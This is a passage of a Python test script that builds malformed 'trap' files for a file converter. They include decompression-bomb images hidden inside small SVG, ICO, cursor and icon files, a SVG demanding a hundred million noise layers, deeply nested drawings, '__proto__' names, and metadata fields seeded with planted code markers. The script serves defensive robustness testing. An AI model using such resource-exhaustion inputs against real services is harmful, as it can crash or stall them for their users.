trap("length-of-eighty-thousand-zeros.tar", tar_of((tar_header(b"PaxHeader", len(_pax), kind=b"x"), _pax), (tar_header(b"a.txt", 2), b"hi")),
     "An extended header whose record gives its length as eighty thousand zeros and a three. Read as a number that is three, and the reader would start again three characters on, eighty thousand digits at a time.", "tar", group="archives", node="succeeds")
trap("brackets-never-closed.fountain", b"\n" + b"(" * 80_000 + b"\nsay\n\nx" + b" " * 80_000 + b"x\n",
     "Eighty thousand opening brackets and not one closing, and a line of eighty thousand spaces between two letters. Each was searched again from every character in it.", "fountain", group="scripts", node="succeeds")
trap("type-is-constructor.fdx", b'<?xml version="1.0"?>\n<FinalDraft DocumentType="Script" Version="5"><Content><Paragraph Type="Action"><Text>Seen.</Text></Paragraph><Paragraph Type="constructor"><Text>Also seen.</Text></Paragraph><Paragraph Type="__proto__"><Text>And this.</Text></Paragraph></Content></FinalDraft>\n',
     "Paragraphs whose kind is given as \"constructor\" and \"__proto__\", names every JavaScript object answers to. They are lines of action like any other of unknown kind, and are kept.", "fdx", group="scripts", node="succeeds")
trap("soft-breaks-eighty-thousand-times.vcf", b"BEGIN:VCARD\r\nVERSION:2.1\r\nFN:Ada\r\nNOTE;ENCODING=QUOTED-PRINTABLE:" + b"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=\r\n" * 80_000 + b"z\r\nEND:VCARD\r\n",
     "A note continued onto the next line eighty thousand times, the old way. The pieces are joined once, not copied for every line.", "vcf", group="contacts", node="succeeds")
trap("html-a-thousand-deep.md", b"# Title\n\n" + b"<div>" * 1000 + b"x" + b"</div>" * 1000 + b"\n",
     "Markdown holding HTML nested a thousand deep. The depth of the Markdown is checked before its HTML is read; now the HTML's is too.", "md", group="text", node="fails", note=TOO_DEEP)
trap("long-and-flat.html", b"<!doctype html><title>Long</title><h1>Long</h1>" + b"<p>a</p>" * 130_000,
     "A hundred and thirty thousand paragraphs, none inside another. It is long, not deep, and converts.", "html", group="text", node="succeeds")


import base64 as _b64


def big_png(width, height):
    """A sound one-bit PNG of any size, in a few kilobytes."""
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 1, 0, 0, 0, 0)) + chunk(b"IDAT", zlib.compress(bytes((width + 7) // 8 + 1) * height, 9)) + chunk(b"IEND", b"")


def svg_of(body, width=100, height=100):
    return ('<svg xmlns="http://www.w3.org/2000/svg" width="%d" height="%d">%s</svg>\n' % (width, height, body)).encode()


COSTLY = "This drawing asks for more work than Omsett will do to draw it"
INSIDE = "This drawing holds a picture too large to convert in a browser"
trap("picture-inside-is-huge.svg", svg_of('<image width="100" height="100" href="data:image/png;base64,%s"/>' % _b64.b64encode(big_png(20000, 20000)).decode()),
     "A drawing of 100 by 100 pixels that carries a picture of 20,000 by 20,000 inside it. The drawing's own size is honest, and says nothing of what it will cost to draw.",
     "svg", group="size", node="fails", note=INSIDE)
trap("noise-a-hundred-million-deep.svg", svg_of('<filter id="f" x="0" y="0" width="1" height="1"><feTurbulence baseFrequency="0.01" numOctaves="100000000"/></filter><rect width="200" height="200" filter="url(#f)"/>', 200, 200),
     "Under 300 bytes, asking for a hundred million layers of noise, each a pass over the whole picture. It would never finish.",
     "svg", group="size", node="fails", note=COSTLY)
trap("three-million-letters.svg", svg_of('<text x="0" y="50" font-size="1">%s</text>' % ("W" * 3_000_000)),
     "One line of three million letters. Setting text slows sharply with its length; eighty thousand took six seconds.",
     "svg", group="size", node="fails", note=COSTLY)
_inner = svg_of('<rect width="100" height="100" fill="red"/>')
for _ in range(25):
    _inner = svg_of('<image width="100" height="100" href="data:image/svg+xml;base64,%s"/>' % _b64.b64encode(_inner).decode())
trap("drawing-in-a-drawing-25-deep.svg", _inner,
     "A drawing that holds a drawing that holds a drawing, twenty-five deep. It ran the renderer out of room and left it unfit for every file after.",
     "svg", group="damage", node="fails", note=COSTLY)


def ico_of(pictures, shared=False, kind=1, size=(16, 16)):
    at = 6 + 16 * len(pictures)
    out = struct.pack("<HHH", 0, kind, len(pictures))
    for data in pictures:
        out += bytes([size[0], size[1], 0, 0, 1, 0, 32, 0]) + struct.pack("<II", len(data), at)
        if not shared:
            at += len(data)
    return out + (pictures[0] if shared else b"".join(pictures))


trap("picture-inside-is-huge.ico", ico_of([big_png(20000, 20000)]),
     "An icon whose list says 16 by 16, which is all a list can say, and whose one picture is 20,000 by 20,000. The converter is told the limit and stops before making room for it.",
     "ico", group="size", node="fails")
trap("twenty-thousand-pictures.pbm", b"P4 1 1\n\0" * 20_000,
     "Twenty thousand pictures of one pixel each, end to end in one file. Its first says 1 by 1, and the rest are never mentioned.",
     "pnm", group="size", node="fails")
trap("comment-ends-the-old-way.pbm", b"P4\n#c\r20000 20000\n1 1\n" + bytes(64),
     "A comment ended with the line break old Macintoshes used. Read as still going on, the size after it is missed and the next two numbers, 1 and 1, are taken for it.",
     "pnm", group="size", guard="refused")
trap("two-widths.pam", b"P7\nWIDTH 1\nHEIGHT 1\nWIDTH 20000\nHEIGHT 20000\nDEPTH 1\nMAXVAL 1\nTUPLTYPE BLACKANDWHITE\nENDHDR\n" + bytes(64),
     "A picture that gives its size twice: 1 by 1, then 20,000 by 20,000. The last one given is the one that counts.",
     "pnm", group="size", guard="refused")
trap("bmi.csv", b"BMI,weight,height\n22.1,70,178\n24.3,81,182\n",
     "A table whose first column is called BMI. Its first two letters are the two that begin a bitmap.",
     "csv", group="identity", node="succeeds")
trap("p1-incidents.md", b"P1 incidents this week\n\n- one\n- two\n",
     'Notes that begin "P1", which is also how the oldest kind of picture file begins.',
     "md", group="identity", node="succeeds")
trap("gif89a.csv", b"GIF89a,b\n1,2\n",
     "A table whose first heading is the six letters every GIF begins with.",
     "csv", group="identity", node="succeeds")
trap("old-header.bmp", b"BM" + struct.pack("<IIII", 74, 0, 26, 12) + struct.pack("<HHHH", 4, 4, 1, 24) + bytes([200]) * 48,
     "A sound bitmap of four pixels by four, with the oldest kind of header. Its size is kept in a different place, and was read as 262,148 by 1,572,865.",
     "bmp", group="unusual", node="succeeds")


# --- Animated PNG ---------------------------------------------------------------------------
# A PNG with more pictures inside it. Each frame after the first is announced by a chunk that
# says where it goes and how long it stays, and its pixels follow in chunks numbered in order.


def fctl(sequence, width, height, x=0, y=0, delay=(1, 10)):
    return chunk(b"fcTL", struct.pack(">IIIIIHHBB", sequence, width, height, x, y, delay[0], delay[1], 0, 0))


def fdat(sequence, raw):
    return chunk(b"fdAT", struct.pack(">I", sequence) + zlib.compress(raw, 9))


def apng_of(frames=2, said=None, width=SMALL_W, height=SMALL_H, second=None, text=b""):
    """A small sound animation: the same picture, `frames` times. `said` is the count it claims."""
    out = SIGNATURE + ihdr(width, height) + chunk(b"acTL", struct.pack(">II", frames if said is None else said, 0)) + text
    out += fctl(0, width, height) + idat(SMALL)
    sequence = 1
    for _ in range(frames - 1):
        out += (second or fctl)(sequence, width, height) + fdat(sequence + 1, SMALL)
        sequence += 2
    return out + IEND


MOVING = apng_of(3)
trap("animation-cut-short.png", MOVING[: len(MOVING) * 2 // 3],
     "An animated PNG cut off in the middle of its second picture. Its first picture is whole, and the first picture is all that is ever read from an animation, so it converts; what was lost was never going to be carried.",
     "apng", group="damage", node="succeeds")
trap("four-billion-frames.png", apng_of(2, said=0xFFFFFFFF),
     "An animation of two pictures that says it has four billion. The count is a claim; the first picture is what is read, and no room is made for the rest.",
     "apng", group="size", node="succeeds")
trap("frame-larger-than-the-picture.png", apng_of(2, second=lambda n, w, h: fctl(n, 60000, 60000)),
     "A second picture that says it is sixty thousand pixels square, in an animation of 64 by 40. Only the first picture is read, at the size the file's own header gives.",
     "apng", group="size", node="succeeds")
trap("animation-named-gif.gif", MOVING,
     "An animated PNG with a .gif name. Both move, and it is the contents that say which this is.",
     "apng", group="identity", mismatch=True, node="succeeds")
trap("frames-out-of-order.png", SIGNATURE + ihdr(SMALL_W, SMALL_H) + chunk(b"acTL", struct.pack(">II", 2, 0)) + fctl(0, SMALL_W, SMALL_H) + idat(SMALL) + fdat(9, SMALL) + fctl(1, SMALL_W, SMALL_H) + IEND,
     "An animation whose second picture comes before the chunk that announces it, numbered out of turn. The first picture is sound, and is what is converted.",
     "apng", group="unusual", node="succeeds")
trap("code.apng", apng_of(2, text=chunk(b"tEXt", b"Comment\x00" + CB) + chunk(b"iTXt", b"XML:com.adobe.xmp\x00\x00\x00\x00\x00" + CB)),
     WHY % "in the comments an animated PNG may carry", "apng", group="code", node="succeeds", absent="omsett_canary")


# --- Cursors, DirectDraw surfaces, FITS and large Photoshop files, all read by ImageMagick ----
for _ext, _label in (("cur", "cursor"), ("dds", "DirectDraw"), ("fits", "FITS"), ("psb", "large Photoshop")):
    _sound = read(_ext, f"sample.{_ext}")
    trap(f"truncated.{_ext}", _sound[: len(_sound) // 2], f"A sound {_label} file cut off halfway through.",
         _ext, node="fails", group="damage", note="This file is damaged: the picture stops partway" if _ext == "psb" else None)

CUR = read("cur", "sample.cur")
_cur = bytearray(CUR)
_cur[18:22] = struct.pack("<I", 0x7FFFFFF0)
trap("bad-offset.cur", bytes(_cur),
     "A cursor whose list points two gigabytes past the end of the file for its picture.",
     "cur", node="fails", group="damage")
trap("picture-inside-is-huge.cur", ico_of([big_png(20000, 20000)], kind=2),
     "A cursor whose list says 16 by 16 and whose one picture is 20,000 by 20,000. The converter is told the limit and stops before making room for it.",
     "cur", group="size", node="fails")
_cur = bytearray(CUR)
_cur[10:14] = struct.pack("<HH", 60000, 60000)
trap("clicks-far-outside.cur", bytes(_cur),
     "A cursor that says the point which does the clicking is sixty thousand pixels away from a picture of 64. That point is never used, so the picture converts.",
     "cur", group="unusual", node="succeeds")
trap("cursor-named-icon.ico", CUR,
     "A cursor with an icon's name. The two differ by one number near the start, and it is that number which says which this is.",
     "cur", group="identity", mismatch=True, node="succeeds")
code("code.cur", ico_of([SIGNATURE + ihdr(SMALL_W, SMALL_H) + chunk(b"tEXt", b"Comment\x00" + CB) + idat(SMALL) + IEND], kind=2, size=(SMALL_W, SMALL_H)),
     WHY % "in the comment of the picture inside a cursor", "cur", node="succeeds", absent="omsett_canary")

DDS = read("dds", "sample.dds")
_dds = bytearray(DDS)
_dds[12:20] = struct.pack("<II", 60000, 60000)
trap("huge-declared.dds", bytes(_dds),
     "A DirectDraw file whose header states 60,000 pixels a side. Refused from the header.",
     "dds", guard="refused", group="size")
_dds = bytearray(DDS)
_dds[28:32] = struct.pack("<I", 0xFFFFFFFF)
trap("four-billion-smaller-copies.dds", bytes(_dds),
     "A DirectDraw file may hold smaller copies of its picture, and says how many. This one says four billion and holds what the sample holds.",
     "dds", group="size", node="succeeds")
_dds = bytearray(DDS)
_dds[4:8] = struct.pack("<I", 4)
trap("header-of-four-bytes.dds", bytes(_dds),
     "A DirectDraw file that says its header is four bytes long. It is always 124, and a file that says otherwise is not taken for one.",
     "unknown", group="identity")
_dds = bytearray(DDS)
_dds[32:76] = (MARK.encode() + bytes(44))[:44]
code("code.dds", bytes(_dds),
     "A DirectDraw file has no place for words, only forty-four spare bytes in its header. Code is written there. Nothing in it may run, and none of it is carried across.",
     "dds", node="succeeds", absent="omsett_canary")


def fits_of(cards, data=b"", end=True):
    """A FITS file: lines of eighty characters, padded to 2880 bytes, then the picture."""
    lines = [("%-8s= %20s" % (key, value)) if key not in ("COMMENT", "HISTORY") else "%-8s%s" % (key, value) for key, value in cards]
    head = "".join(line.ljust(80)[:80] for line in lines + (["END"] if end else [])).encode("latin-1")
    head += b" " * (-len(head) % 2880)
    return head + data + bytes(-len(data) % 2880)


def fits_grey(width, height, extra=(), bits=8, said=None):
    cards = [("SIMPLE", "T"), ("BITPIX", bits), ("NAXIS", 2), ("NAXIS1", (said or (width, height))[0]), ("NAXIS2", (said or (width, height))[1])]
    return fits_of(cards + list(extra), bytes(range(256)) * (width * height * abs(bits) // 8 // 256 + 1))[: None]


trap("huge-declared.fits", fits_grey(16, 16, said=(300000, 300000)),
     "A FITS file whose header states 300,000 pixels a side and holds 256. Refused from the header.",
     "fits", guard="refused", group="size")
trap("size-given-twice.fits", fits_grey(16, 16, extra=[("NAXIS1", 60000), ("NAXIS2", 60000)]),
     "A FITS header that gives its size as 16 by 16 and then, further down, as 60,000 by 60,000. The last one given is the one a reader ends up with, and it is the one checked.",
     "fits", guard="refused", group="size")
trap("header-never-ends.fits", fits_of([("SIMPLE", "T"), ("BITPIX", 8), ("NAXIS", 2), ("NAXIS1", 16), ("NAXIS2", 16)] + [("COMMENT", " still the header")] * 4000, bytes(range(256)), end=False),
     "A FITS header is a list of lines that stops at one saying END. This has four thousand lines and no END.",
     "fits", group="damage", node="fails")
trap("no-picture.fits", fits_of([("SIMPLE", "T"), ("BITPIX", 8), ("NAXIS", 0)]),
     "A FITS file that is sound and holds no picture at all: only a header. That makes it text from its first letter to its last, and a file that is all text is not taken for a picture.",
     "unknown", group="unusual")
trap("a-thousand-pictures.fits", fits_of([("SIMPLE", "T"), ("BITPIX", 8), ("NAXIS", 3), ("NAXIS1", 4), ("NAXIS2", 4), ("NAXIS3", 1000)], bytes(16000)),
     "A FITS file holding a thousand pictures of four pixels each. A file may hold several; past 256 the converter stops counting and refuses.",
     "fits", group="size", node="fails")
trap("bits-that-are-not.fits", fits_grey(16, 16, bits=7),
     "A FITS file that says each pixel takes seven bits. The format allows 8, 16, 32 and 64, and nothing between.",
     "fits", group="damage", node="fails")
trap("words-that-begin-like-fits.fits", ("SIMPLE  =                    T / only somebody's notes\n" + "A line of plain text.\n" * 20).encode(),
     "Plain text whose first line is the one a FITS file opens with. A file that is text all the way through is not a picture, whatever its first line says.",
     "unknown", group="identity")
code("code.fits", fits_grey(16, 16, extra=[("COMMENT", " " + CANARY[:70]), ("HISTORY", " " + MARK), ("COMMENT", " " + SHELL), ("OBJECT", "'%s'" % MARK[:18])]),
     WHY % "in the notes a FITS header carries, cut to the eighty characters a line holds", "fits", node="succeeds", absent="omsett_canary")

PSB = read("psb", "sample.psb")
_psb = bytearray(PSB)
_psb[14:22] = struct.pack(">II", 300000, 300000)
trap("huge-declared.psb", bytes(_psb),
     "A large Photoshop file whose header states 300,000 pixels a side. The format allows it; no browser tab has ninety billion pixels of room. Refused from the header.",
     "psb", guard="refused", group="size")
trap("large-file-named-psd.psd", PSB,
     "A large-document Photoshop file with the ordinary format's name. The two open with the same four letters, and the number after them says which this is.",
     "psb", group="identity", mismatch=True, node="succeeds")
_psb = bytearray(PSB)
_psb[4:6] = struct.pack(">H", 3)
trap("version-three.psd", bytes(_psb),
     "A Photoshop file that says it is version 3. There are only two: 1 is a PSD and 2 is the large format. It is read as neither.",
     "psd", group="damage", node="fails", note="This file is damaged: the file gives a version that does not exist")
_psb = bytearray(PSB)
_psb[30:34] = struct.pack(">I", 0x7FFFFFFF)
trap("notes-longer-than-the-file.psb", bytes(_psb),
     "A large Photoshop file whose section of notes and settings says it is two gigabytes long, in a file of 130 KB. The lengths are added up before the file is read, and this one does not fit.",
     "psb", group="damage", node="fails", note="This file is damaged: a part of the file is longer than the file")
_at = 26 + 4 + struct.unpack(">I", PSB[26:30])[0]
_had = struct.unpack(">I", PSB[_at:_at + 4])[0]
_xmp = b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><dc:description>' + XML_CANARY + b"</dc:description></x:xmpmeta>"
_block = b"8BIM" + struct.pack(">HHI", 0x0424, 0, len(_xmp)) + _xmp + bytes(len(_xmp) % 2)
_block += b"8BIM" + struct.pack(">HHI", 0x03EC, 0, len(CB)) + CB + bytes(len(CB) % 2)
code("code.psb", PSB[:_at] + struct.pack(">I", _had + len(_block)) + _block + PSB[_at + 4:],
     WHY % "in the description and the notes a Photoshop file keeps beside its picture", "psb", node="succeeds", absent="omsett_canary")


# --- Mac icons, read by Omsett's own code -----------------------------------------------------
ICNS = read("icns", "sample.icns")


def icns_of(entries, said=None):
    """A Mac icon: (type, bytes) pairs. `said` replaces the length an entry gives for itself."""
    body = b"".join(kind + struct.pack(">I", (said or {}).get(kind, len(data) + 8)) + data for kind, data in entries)
    return b"icns" + struct.pack(">I", len(body) + 8) + body


def packed(side, colour=(40, 120, 200), runs=True):
    """The old packing of a flat square: each channel as runs of one value, or spelled out."""
    out = b"\0\0\0\0" if side == 128 else b""
    for value in colour:
        left = side * side
        while left:
            n = min(left, 130 if runs else 128)
            if runs and n >= 3:
                out += bytes([n + 125, value])
            else:
                n = min(n, 128)
                out += bytes([n - 1]) + bytes([value]) * n
            left -= n
    return out


SMALL_PNG = SIGNATURE + ihdr(SMALL_W, SMALL_H) + idat(SMALL) + IEND
trap("truncated.icns", ICNS[: len(ICNS) // 2],
     "A sound Mac icon cut off halfway through. Its one picture says it runs past the end of the file, so there is no picture to read.",
     "icns", node="fails", group="damage", note="No picture could be found in this icon")
_png = bytearray(SMALL_PNG)
_png[-20] ^= 0xFF
trap("picture-inside-is-damaged.icns", icns_of([(b"ic07", bytes(_png))]),
     "A Mac icon whose list is sound and whose one picture has a byte changed. The picture is handed on as it is, so it is checked from end to end first.",
     "icns", node="fails", group="damage", note="The picture inside this icon is damaged")
trap("picture-inside-is-huge.icns", icns_of([(b"ic10", big_png(40000, 40000))]),
     "A Mac icon whose largest picture is named for 1,024 pixels and is in fact 40,000 by 40,000. The size checked is the one the picture itself gives.",
     "icns", guard="refused", group="size")
trap("named-for-one-size-holds-another.icns", icns_of([(b"ic10", SMALL_PNG)]),
     "An entry named for a picture of 1,024 pixels that holds one of 64 by 40. The name is a label; the picture is what is read, at the size it really is.",
     "icns", node="succeeds", group="unusual")
trap("entry-longer-than-the-file.icns", icns_of([(b"ic08", SMALL_PNG)], said={b"ic08": 0x7FFFFFF0}),
     "A Mac icon whose one entry says it is two gigabytes long. The list ends where an entry does not fit.",
     "icns", node="fails", group="damage", note="No picture could be found in this icon")
trap("entry-of-no-length.icns", icns_of([(b"TOC ", b""), (b"ic08", SMALL_PNG)], said={b"TOC ": 0}),
     "An entry that gives its length as nothing, less than the eight bytes of its own label. A reader that stepped forward by that length would never move.",
     "icns", node="fails", group="damage", note="No picture could be found in this icon")
trap("ten-thousand-entries.icns", icns_of([(b"info", b"")] * 10000 + [(b"ic07", SMALL_PNG)]),
     "Ten thousand empty entries, and a picture after them. A real icon has a dozen or two; past 256 the list is not followed.",
     "icns", node="fails", group="size", note="No picture could be found in this icon")
trap("the-old-kind.icns", icns_of([(b"il32", packed(32)), (b"l8mk", bytes([200]) * 1024), (b"it32", packed(128)), (b"t8mk", bytes(range(256)) * 64)]),
     "A Mac icon from before 2007, with its colours packed the old way and its transparency kept apart. The larger of its two pictures is unpacked and converted.",
     "icns", node="succeeds", group="unusual")
trap("old-kind-without-transparency.icns", icns_of([(b"ih32", packed(48, runs=False))]),
     "An old Mac icon with no entry for its transparency. It is read as a picture with none.",
     "icns", node="succeeds", group="unusual")
trap("old-kind-overruns.icns", icns_of([(b"il32", bytes([255, 7]) * 400)]),
     "An old Mac icon whose packed colours say to repeat a value more times than the picture has pixels. Every count is checked against the room left.",
     "icns", node="fails", group="damage", note="The picture inside this icon is damaged")
trap("old-kind-stops-early.icns", icns_of([(b"il32", packed(32)[:20])]),
     "An old Mac icon whose packed colours stop a third of the way through the first of them.",
     "icns", node="fails", group="damage", note="The picture inside this icon is damaged")
trap("transparency-of-the-wrong-size.icns", icns_of([(b"il32", packed(32)), (b"l8mk", bytes(7))]),
     "An old Mac icon of 32 by 32 whose transparency covers seven pixels. The two must agree.",
     "icns", node="fails", group="damage", note="The picture inside this icon is damaged")
trap("jpeg-2000-inside.icns", icns_of([(b"ic08", read("jp2", "sample.jp2"))]),
     "A Mac icon from the years when its pictures were kept as JPEG 2000. Omsett does not read those out of an icon yet, and says so.",
     "icns", node="fails", group="unusual", note="This icon keeps its pictures as JPEG 2000, which Omsett cannot yet read out of an icon")
trap("icon-named-png.png", ICNS,
     "A Mac icon with a .png name. It holds a PNG, but it is not one, and the contents say which this is.",
     "icns", group="identity", mismatch=True, node="succeeds")
code("code.icns", icns_of([(b"info", b'<?xml version="1.0"?><plist><dict><key>note</key><string>' + XML_CANARY + b"</string></dict></plist>"), (b"name", CB),
                           (b"ic07", SIGNATURE + ihdr(SMALL_W, SMALL_H) + chunk(b"tEXt", b"Comment\x00" + CB) + chunk(b"iTXt", b"XML:com.adobe.xmp\x00\x00\x00\x00\x00" + CB) + idat(SMALL) + IEND)]),
     WHY % "in the notes a Mac icon carries and in the comments of the picture inside it", "icns", node="succeeds", absent="omsett_canary")


# --- DICOM, the format of medical scans, read by ImageMagick ----------------------------------
# None of these came from a scanner or a person. dicom.py writes each from the test pattern.
from dicom import about, dicom, element, opening, pattern, picture  # noqa: E402

DCM = read("dcm", "sample.dcm")
DCM_W, DCM_H = 320, 200
DCM_PIXELS = pattern(DCM_W, DCM_H)
DAMAGED = "This file is damaged: %s"
# A list that does not give its length: where it begins, where an entry of it begins, and where it ends.
LIST_OPEN = lambda group, number: struct.pack("<HH", group, number) + b"SQ\x00\x00" + struct.pack("<I", 0xFFFFFFFF)
ENTRY = struct.pack("<HHI", 0xFFFE, 0xE000, 0xFFFFFFFF)
ENTRY_END = struct.pack("<HHI", 0xFFFE, 0xE00D, 0)
LIST_END = struct.pack("<HHI", 0xFFFE, 0xE0DD, 0)

trap("truncated.dcm", DCM[: len(DCM) // 2],
     "A sound scan cut off halfway through. The picture says how long it is, and the file ends before that.",
     "dcm", node="fails", group="damage", note=DAMAGED % "the picture stops partway")
trap("huge-declared.dcm", opening() + about() + picture(60000, 60000, bytes(64)),
     "A scan of a few hundred bytes that says its picture is 60,000 by 60,000.",
     "dcm", guard="refused", group="size")
trap("picture-shorter-than-it-says.dcm", dicom(DCM_W, DCM_H, DCM_PIXELS[:1000]),
     "A scan that says 320 by 200 and holds a thousand bytes of picture, all of them present. A decoder fills in the rest; the sum is done first.",
     "dcm", node="fails", group="damage", note=DAMAGED % "the picture is shorter than the size it gives")
trap("picture-two-gigabytes-long.dcm", opening() + about() + picture(DCM_W, DCM_H, DCM_PIXELS, said=0x7FFFFFF0),
     "A sound scan whose picture says it is two gigabytes long.",
     "dcm", node="fails", group="damage", note=DAMAGED % "the picture stops partway")
trap("no-picture.dcm", (opening() + about() + picture(DCM_W, DCM_H, b""))[:-12],
     "Everything a scan says about its picture, and no picture. Reports and measurements are kept in files like this.",
     "dcm", node="fails", group="unusual", note=DAMAGED % "the file holds no picture")
trap("note-longer-than-the-file.dcm", opening() + about(extra=struct.pack("<HH", 8, 0x2111) + b"UT\x00\x00" + struct.pack("<I", 0x7FFFFFF0)) + picture(DCM_W, DCM_H, DCM_PIXELS),
     "A scan with a note that says it is two gigabytes long, before the picture.",
     "dcm", node="fails", group="damage", note=DAMAGED % "a part of the file is longer than the file")
trap("lists-forty-deep.dcm", opening() + about() + (LIST_OPEN(8, 0x1115) + ENTRY) * 40 + picture(DCM_W, DCM_H, DCM_PIXELS),
     "A scan with forty lists opened one inside the other and none closed. Real files go three or four deep; past 32 the file is turned away.",
     "dcm", node="fails", group="damage", note=DAMAGED % "its lists sit deeper inside one another than any real file needs")
trap("a-huge-picture-inside-a-list.dcm",
     opening() + about(extra=LIST_OPEN(8, 0x1115) + ENTRY + element(0x28, 0x10, "US", 60000) + element(0x28, 0x11, "US", 60000) + element(0x7FE0, 0x10, "OW", bytes(64)) + ENTRY_END + LIST_END)
     + picture(DCM_W, DCM_H, DCM_PIXELS),
     "A sound scan that carries, in a list beside it, the description of a picture 60,000 by 60,000. A scan may hold a small copy of itself this way. The size and the picture are taken from the scan itself, never from a list inside it.",
     "dcm", node="succeeds", group="unusual")
trap("two-hundred-thousand-pictures.dcm", opening() + about() + picture(1, 1, bytes(600000), frames=200000),
     "A scan that says it is a series of two hundred thousand pictures of one pixel each, and is. The converter is told how many pictures a file may hold and stops there.",
     "dcm", node="fails", group="size")
trap("grey.dcm", dicom(DCM_W, DCM_H, bytes(DCM_PIXELS[1::3]), colour=False),
     "A sound scan in shades of grey, as nearly all real ones are.",
     "dcm", node="succeeds", group="unusual")
trap("kinds-left-out.dcm", opening("1.2.840.10008.1.2") + about(implicit=True) + picture(DCM_W, DCM_H, DCM_PIXELS, implicit=True),
     "A sound scan written the older way, in which no value says what kind it is. Many scanners still write this.",
     "dcm", node="succeeds", group="unusual")
trap("scan-named-png.png", DCM,
     "A scan with a .png name. The contents say what it is.",
     "dcm", group="identity", mismatch=True, node="succeeds")
trap("letters-without-a-scan.dcm", b"\x00" * 128 + b"DICM",
     "The 132 bytes every scan opens with, and nothing after them.",
     "dcm", node="fails", group="damage", note=DAMAGED % "the file does not say how large its picture is")
code("code.dcm", opening() + about(patient=MARK, extra=element(8, 0x80, "LO", CB) + element(8, 0x1030, "LO", CB) + element(8, 0x2111, "ST", CB)) + picture(DCM_W, DCM_H, DCM_PIXELS),
     WHY % "as the patient's name, the hospital's, and the description of the examination", "dcm", node="succeeds", absent="omsett_canary")


# --- DNG, the open camera RAW format, read by ImageMagick -------------------------------------
# No camera made any of these. dng.py writes each from the test pattern.
import dng as D  # noqa: E402

DNG = read("dng", "sample.dng")
DNG_W, DNG_H = 320, 200
DNG_RGB = pattern(DNG_W, DNG_H)
DNG_PIXELS = D.sixteen(DNG_RGB)


def dng_with_preview(sub_lists=None, preview=(32, 20)):
    """A DNG laid out as a camera lays it out: a small preview first, and the real picture in a list the first one names."""
    tw, th = preview
    small = bytes(pattern(tw, th))

    def build(sub_at, small_at, raw_at):
        first = {**D.colour(), D.SUBFILE: (D.LONG, 1), D.WIDTH: (D.LONG, tw), D.HEIGHT: (D.LONG, th), D.BITS: (D.SHORT, [8, 8, 8]),
                 D.PACKING: (D.SHORT, 1), D.KIND: (D.SHORT, D.RGB), D.STRIPS: (D.LONG, small_at), D.SAMPLES: (D.SHORT, 3), D.ROWS: (D.LONG, th),
                 D.COUNTS: (D.LONG, len(small)), D.PLANES: (D.SHORT, 1), D.SUB_LISTS: (D.LONG, sub_lists(sub_at) if sub_lists else sub_at)}
        a = D.ifd(first, 8)
        return a, D.ifd(D.image(DNG_W, DNG_H, raw_at, len(DNG_PIXELS)), 8 + len(a))

    a, b = build(0, 0, 0)
    sub_at = 8 + len(a)
    a, b = build(sub_at, sub_at + len(b), sub_at + len(b) + len(small))
    return b"II*\0" + struct.pack("<I", 8) + a + b + small + DNG_PIXELS


trap("truncated.dng", DNG[: len(DNG) // 2],
     "A sound raw file cut off halfway through its picture.",
     "dng", node="fails", group="damage")
trap("huge-declared.dng", D.dng(DNG_W, DNG_H, bytes(64), said=(60000, 60000)),
     "A raw file of a few hundred bytes that says its picture is 60,000 by 60,000.",
     "dng", guard="refused", group="size")
trap("picture-shorter-than-it-says.dng", D.dng(DNG_W, DNG_H, DNG_PIXELS[:5000]),
     "A raw file that says 320 by 200 and holds five thousand bytes of picture.",
     "dng", node="fails", group="damage")
trap("as-a-sensor-records.dng", D.dng(DNG_W, DNG_H, D.as_mosaic(DNG_W, DNG_H, DNG_RGB), mosaic=True),
     "A raw file as a camera really writes one: a single value to a pixel, behind a grid of red, green and blue. The colours are worked out from the neighbours.",
     "dng", node="succeeds", group="unusual")
trap("preview-first.dng", dng_with_preview(),
     "A raw file laid out as a camera lays it out: a preview of 32 by 20 first, and the real picture in a list the first one names. It is the real picture that is sized and converted.",
     "dng", node="succeeds", group="unusual")
trap("camera-held-sideways.dng", D.dng(DNG_W, DNG_H, DNG_PIXELS, change=lambda e: e.update({D.TURNED: (D.SHORT, 6)})),
     "A raw file from a camera held on its side: the picture as the sensor lay, 320 by 200, and a note of which way is up. It comes out turned, 200 by 320.",
     "dng", node="succeeds", group="unusual")
trap("list-names-itself.dng", dng_with_preview(sub_lists=lambda at: 8),
     "A raw file whose first list names itself as the list of the real picture. Followed without care, that is a circle with no end. It is followed once, comes to nothing, and the file is turned away.",
     "dng", node="fails", group="damage")
trap("picture-says-two-gigabytes.dng", D.dng(DNG_W, DNG_H, DNG_PIXELS, change=lambda e: e.update({D.COUNTS: (D.LONG, 0x7FFFFFF0)})),
     "A sound raw file whose picture says it is two gigabytes long. The picture is all there, and is read at the size the file gives for it.",
     "dng", node="succeeds", group="unusual")
trap("raw-named-tiff.tif", DNG,
     "A raw file with a TIFF's name. Every DNG is also a TIFF, and what it holds is not a finished picture. The contents say which this is.",
     "dng", group="identity", mismatch=True, node="succeeds")
code("code.dng", D.dng(DNG_W, DNG_H, DNG_PIXELS, change=lambda e: e.update({
    D.MAKE: (D.ASCII, MARK), D.MODEL: (D.ASCII, CANARY), D.DESCRIPTION: (D.ASCII, CANARY), D.CAMERA: (D.ASCII, CANARY),
    D.XMP: (D.BYTE, b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description>' + XML_CANARY + b"</rdf:Description></rdf:RDF></x:xmpmeta>")})),
     WHY % "as the camera's maker and model, the picture's description, and its notes", "dng", node="succeeds", absent="omsett_canary")

# --- workbooks from before 2007: XLS -------------------------------------------------------------
# An old workbook is two things to lie about, one inside the other. Outside, a small filing
# system: sectors, a table of which follows which, a directory of streams, every one of them a
# number that can point in a circle or past the end. Inside, a row of records that give lengths,
# counts and places of their own. Each of these is sound but for the one thing said.
import xls as X  # noqa: E402

G = "workbooks"
XLS = read("xls", "sample.xls")
NOT_XLS = "This file is not a valid XLS workbook"
BOOK = lambda **more: X.workbook(X.SHEETS, X.TEXTS, X.FORMATS, X.STYLES, **{"hidden": ("Secret",), **more})
filed = lambda book, **more: X.container([("Workbook", book)], **more)


def circle(parts):
    """The table says the first sector of the workbook is followed by itself."""
    parts["table"][0] = 0


def past_the_end(parts):
    parts["table"][1] = 0x00FFFFFF


def directory_in_a_circle(parts):
